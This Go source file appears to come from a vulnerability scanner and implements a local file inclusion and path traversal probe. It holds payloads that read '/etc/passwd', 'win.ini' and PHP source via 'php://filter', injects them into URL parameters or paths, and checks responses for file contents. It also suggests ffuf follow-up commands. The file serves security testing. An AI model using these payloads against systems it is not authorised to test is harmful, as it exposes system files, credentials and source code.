package probes

import (
	"fmt"
	"net/url"
	"strings"

	"github.com/user/vantage/core"
)

// lfiPayloads covers path traversal + LFI for common parameter patterns.
var lfiPayloads = []string{
	"../../../etc/passwd",
	"....//....//....//etc/passwd",
	"..%2F..%2F..%2Fetc%2Fpasswd",
	"%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
	"/etc/passwd",
	"../../../windows/win.ini",
	"..%5C..%5C..%5Cwindows%5Cwin.ini",
	"php://filter/convert.base64-encode/resource=index.php",
	"php://filter/read=convert.base64-encode/resource=../config.php",
	"file:///etc/passwd",
}

// lfiIndicators are strings present in successfully read system files.
var lfiIndicators = []string{
	"root:x:",
	"root:0:0:",
	"[extensions]",    // win.ini
	"for 16-bit",      // win.ini
	"base64",          // php://filter response prefix
}

// LFIProbe detects local file inclusion and path traversal.
type LFIProbe struct{}

func (p *LFIProbe) Name() string { return "lfi_path_traversal" }

func (p *LFIProbe) Run(sess *core.Session, h core.Hypothesis, ex *ProbeExecutor) (Result, error) {
	res := Result{ProbeType: p.Name(), Target: h.Endpoint}

	u, err := url.Parse(h.Endpoint)
	if err != nil {
		return res, fmt.Errorf("parse endpoint: %w", err)
	}
	params := u.Query()
	if len(params) == 0 {
		// Some LFI endpoints use path segments — try appending traversal to base path.
		for _, payload := range lfiPayloads[:4] {
			testURL := u.String() + "/" + payload
			body, statusCode, _ := ex.Fetch(testURL)
			if statusCode == 403 || statusCode == 429 {
				res.Anomaly = core.AnomalyWAFBlock
				continue
			}
			if ok, ind := containsLFIIndicator(body); ok {
				res.Confirmed = true
				res.Anomaly = core.AnomalyExpected
				res.Evidence = fmt.Sprintf("LFI via path: %q → indicator: %s", payload, ind)
				res.RawOutput = truncate(body, 400)
				return res, nil
			}
		}
		if res.Anomaly == "" {
			res.Anomaly = AnomalyNeutral
		}
		return res, nil
	}

	for param := range params {
		for _, payload := range lfiPayloads {
			testURL := injectParam(u, param, payload)
			body, statusCode, _ := ex.Fetch(testURL)

			if statusCode == 403 || statusCode == 429 {
				res.Anomaly = core.AnomalyWAFBlock
				continue
			}
			if ok, ind := containsLFIIndicator(body); ok {
				res.Confirmed = true
				res.Anomaly = core.AnomalyExpected
				res.Evidence = fmt.Sprintf("LFI on param %q payload %q — indicator: %s", param, payload, ind)
				res.RawOutput = truncate(body, 400)
				return res, nil
			}
		}
	}

	if res.Anomaly == "" {
		res.Anomaly = AnomalyNeutral
	}
	return res, nil
}

func containsLFIIndicator(body string) (bool, string) {
	lower := strings.ToLower(body)
	for _, ind := range lfiIndicators {
		if strings.Contains(lower, strings.ToLower(ind)) {
			return true, ind
		}
	}
	return false, ""
}

func nextStepsLFI(endpoint string) []string {
	return []string{
		fmt.Sprintf("ffuf -u '%s?FUZZ=../../../etc/passwd' -w /usr/share/seclists/Fuzzing/LFI/LFI-gracefulsecurity-linux.txt", endpoint),
		fmt.Sprintf("# Try php://filter for source disclosure: ?file=php://filter/convert.base64-encode/resource=index"),
	}
}
